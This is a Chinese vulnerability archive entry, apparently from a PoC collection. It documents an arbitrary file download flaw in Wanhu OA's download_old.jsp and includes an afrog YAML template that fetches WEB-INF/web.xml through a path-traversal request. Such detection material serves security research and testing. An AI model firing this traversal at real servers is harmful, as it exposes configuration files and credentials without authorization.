---
title: 'wanhu-oa-download-old-file-read: 万户OA download_old.jsp 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: 万户OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-download-old-file-read.yaml
biupoc_url: https://poc.biu.life/ti/fNxlaZw49j5E5Lma9Z_y6Sl2OidBfp5-0TC7X6JonDNFGV2DUpmZ_NotGV21dPTS--ypvTzQpViuiOIU7OozWCYBXOwOV4wMnm2O698D4NFNa92PJEbpJB46mSPhbv6VLC43wXBAtw
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-download_old.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20download_old.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://www.hackjie.com/docs/3346.html
- https://cn-sec.com/archives/1495070.html
- https://qkl.seebug.org/vuldb/ssvid-96189
- https://vulners.com/seebug/SSV:96189
- https://www.saury.net/1235.html
---

# wanhu-oa-download-old-file-read: 万户OA download_old.jsp 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fNxlaZw49j5E5Lma9Z_y6Sl2OidBfp5-0TC7X6JonDNFGV2DUpmZ_NotGV21dPTS--ypvTzQpViuiOIU7OozWCYBXOwOV4wMnm2O698D4NFNa92PJEbpJB46mSPhbv6VLC43wXBAtw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：万户OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

万户OA download_old.jsp文件存在任意文件下载漏洞，攻击者通过漏洞可以下载服务器上的任意文件app="万户网络-ezOFFICE"

## PoC

```yaml
id: wanhu-oa-download-old-file-read

info:
  name: 万户OA download_old.jsp 任意文件下载漏洞
  author: zan8in
  severity: high
  description: |
    万户OA download_old.jsp文件存在任意文件下载漏洞，攻击者通过漏洞可以下载服务器上的任意文件
    app="万户网络-ezOFFICE"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20download_old.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /defaultroot/download_old.jsp?path=..&name=x&FileName=WEB-INF/web.xml
    expression: response.status == 200 && response.body.bcontains(b'<web-app') && response.body.bcontains(b'</web-app>') 
expression: r0()
```

独立文件：[`pocs/2025/2025_wanhu-oa-download-old-file-read-万户oa-download-old-jsp-任意文件下载漏洞.yaml`](../../pocs/2025/2025_wanhu-oa-download-old-file-read-万户oa-download-old-jsp-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-download-old-file-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-download_old.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20download_old.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://www.hackjie.com/docs/3346.html
- https://cn-sec.com/archives/1495070.html
- https://qkl.seebug.org/vuldb/ssvid-96189
- https://vulners.com/seebug/SSV:96189
- https://www.saury.net/1235.html
